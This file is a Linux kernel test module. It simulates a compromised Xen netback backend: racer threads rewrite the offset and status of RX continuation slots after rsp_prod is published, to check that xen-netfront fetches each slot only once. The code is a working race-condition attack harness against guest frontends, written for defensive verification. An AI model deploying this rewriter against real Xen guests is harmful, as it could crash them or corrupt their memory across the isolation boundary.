// SPDX-License-Identifier: GPL-2.0
/*
 * Test module for xen-netfront RX single-fetch verification.
 * Loaded in a throwaway netback qube (e2e-gx-nb) to simulate a compromised
 * backend that rewrites a continuation RX response slot right after
 * xen-netback pushes rsp_prod.
 */
#include "common.h"
#include <linux/kthread.h>
#include <linux/delay.h>
#include <linux/debugfs.h>
#include <linux/seq_file.h>

static char *ifname = "";
module_param(ifname, charp, 0444);

static unsigned int bad_offset = 4000;
module_param(bad_offset, uint, 0644);

static int bad_status = 3000;
module_param(bad_status, int, 0644);

static unsigned int delay_step_ns = 250;
module_param(delay_step_ns, uint, 0644);

static unsigned int max_delay_ns = 30000;
module_param(max_delay_ns, uint, 0644);

static bool active = true;
module_param(active, bool, 0644);

static atomic_long_t batches_cnt;
static atomic_long_t multi_frames_cnt;
static atomic_long_t raced_slots_cnt;

struct racer_ctx {
	struct xenvif_queue *q;
	struct task_struct *task;
};

static struct net_device *target_dev;
static struct racer_ctx *racers;
static unsigned int num_racers;
static struct dentry *dbg_file;

static int racer_thread(void *data)
{
	struct racer_ctx *ctx = data;
	struct xenvif_queue *q = ctx->q;
	RING_IDX last_prod;
	unsigned int spin = 0;
	unsigned int delay_ns = 0;

	if (!q->rx.sring)
		return 0;

	last_prod = READ_ONCE(q->rx.sring->rsp_prod);

	while (!kthread_should_stop()) {
		RING_IDX prod;
		RING_IDX idx;

		if (!READ_ONCE(active)) {
			last_prod = READ_ONCE(q->rx.sring->rsp_prod);
			msleep(10);
			continue;
		}
		prod = READ_ONCE(q->rx.sring->rsp_prod);
		unsigned int guard = 0;
		unsigned int rsize = RING_SIZE(&q->rx);

		if (prod == last_prod) {
			if (++spin >= 2048) {
				spin = 0;
				cond_resched();
			} else {
				cpu_relax();
			}
			continue;
		}
		spin = 0;

		if (!READ_ONCE(active)) {
			last_prod = prod;
			continue;
		}

		atomic_long_inc(&batches_cnt);
		idx = last_prod;

		while ((s32)(prod - idx) > 0 && guard++ < rsize) {
			struct xen_netif_rx_response *r0 = RING_GET_RESPONSE(&q->rx, idx);
			u16 flags = READ_ONCE(r0->flags);
			RING_IDX next, end;
			struct xen_netif_rx_response *trsp;
			u16 orig_off;
			s16 orig_st;
			long hit;

			if (!(flags & XEN_NETRXF_more_data)) {
				idx++;
				continue;
			}

			atomic_long_inc(&multi_frames_cnt);
			next = idx + 1;

			if (flags & XEN_NETRXF_extra_info) {
				unsigned int eguard = 0;

				while ((s32)(prod - next) > 0 && eguard++ < 8) {
					struct xen_netif_extra_info *ex =
						(struct xen_netif_extra_info *)
						RING_GET_RESPONSE(&q->rx, next);
					u16 ef = READ_ONCE(ex->flags);

					next++;
					if (!(ef & XEN_NETIF_EXTRA_FLAG_MORE))
						break;
				}
			}

			if ((s32)(prod - next) <= 0)
				break;

			end = next;
			while ((s32)(prod - end) > 0 && guard++ < rsize) {
				struct xen_netif_rx_response *rn =
					RING_GET_RESPONSE(&q->rx, end);
				u16 nf = READ_ONCE(rn->flags);

				end++;
				if (!(nf & XEN_NETRXF_more_data))
					break;
			}

			if (delay_ns) {
				if (delay_ns >= 1000)
					udelay(delay_ns / 1000);
				if (delay_ns % 1000)
					ndelay(delay_ns % 1000);
			}
			delay_ns += READ_ONCE(delay_step_ns);
			if (delay_ns > READ_ONCE(max_delay_ns))
				delay_ns = 0;

			trsp = RING_GET_RESPONSE(&q->rx, next);
			orig_off = READ_ONCE(trsp->offset);
			orig_st = READ_ONCE(trsp->status);
			WRITE_ONCE(trsp->offset, (u16)READ_ONCE(bad_offset));
			WRITE_ONCE(trsp->status, (s16)READ_ONCE(bad_status));
			smp_wmb();

			hit = atomic_long_inc_return(&raced_slots_cnt);
			if (hit <= 5) {
				pr_info("q%u slot=%u (frame %u..%u) orig=(off=%u,st=%d) -> bad=(off=%u,st=%d)\n",
					q->id, next, idx, end - 1,
					orig_off, orig_st,
					bad_offset, bad_status);
			}

			idx = end;
		}

		last_prod = prod;
	}

	return 0;
}

static int stats_show(struct seq_file *m, void *v)
{
	seq_printf(m, "ifname=%s active=%d batches=%ld multi_frames=%ld raced_slots=%ld bad_offset=%u bad_status=%d\n",
		   ifname, active,
		   atomic_long_read(&batches_cnt),
		   atomic_long_read(&multi_frames_cnt),
		   atomic_long_read(&raced_slots_cnt),
		   bad_offset, bad_status);
	return 0;
}
DEFINE_SHOW_ATTRIBUTE(stats);

static int __init nb_rx_racer_init(void)
{
	struct xenvif *vif;
	unsigned int i;

	if (!ifname || !ifname[0]) {
		pr_err("ifname parameter is required\n");
		return -EINVAL;
	}

	target_dev = dev_get_by_name(&init_net, ifname);
	if (!target_dev) {
		pr_err("netdev %s not found\n", ifname);
		return -ENODEV;
	}

	vif = netdev_priv(target_dev);
	if (!vif || !vif->queues || !vif->num_queues) {
		pr_err("netdev %s has no active xenvif queues\n", ifname);
		dev_put(target_dev);
		target_dev = NULL;
		return -EINVAL;
	}

	num_racers = vif->num_queues;
	racers = kcalloc(num_racers, sizeof(*racers), GFP_KERNEL);
	if (!racers) {
		dev_put(target_dev);
		target_dev = NULL;
		return -ENOMEM;
	}

	for (i = 0; i < num_racers; i++) {
		racers[i].q = &vif->queues[i];
		racers[i].task = kthread_run(racer_thread, &racers[i],
					     "nb_rx_racer/%u", i);
		if (IS_ERR(racers[i].task)) {
			int err = PTR_ERR(racers[i].task);

			racers[i].task = NULL;
			while (i--) {
				if (racers[i].task)
					kthread_stop(racers[i].task);
			}
			kfree(racers);
			racers = NULL;
			dev_put(target_dev);
			target_dev = NULL;
			return err;
		}
	}

	dbg_file = debugfs_create_file("nb_rx_racer", 0444, NULL, NULL, &stats_fops);
	pr_info("started on %s (%u queues) bad_offset=%u bad_status=%d delay_step_ns=%u max_delay_ns=%u\n",
		ifname, num_racers, bad_offset, bad_status, delay_step_ns, max_delay_ns);
	return 0;
}

static void __exit nb_rx_racer_exit(void)
{
	unsigned int i;

	debugfs_remove(dbg_file);
	if (racers) {
		for (i = 0; i < num_racers; i++) {
			if (racers[i].task)
				kthread_stop(racers[i].task);
		}
		kfree(racers);
	}
	if (target_dev)
		dev_put(target_dev);

	pr_info("stopped: batches=%ld multi_frames=%ld raced_slots=%ld\n",
		atomic_long_read(&batches_cnt),
		atomic_long_read(&multi_frames_cnt),
		atomic_long_read(&raced_slots_cnt));
}

module_init(nb_rx_racer_init);
module_exit(nb_rx_racer_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Test-only xen-netback RX response rewriter");
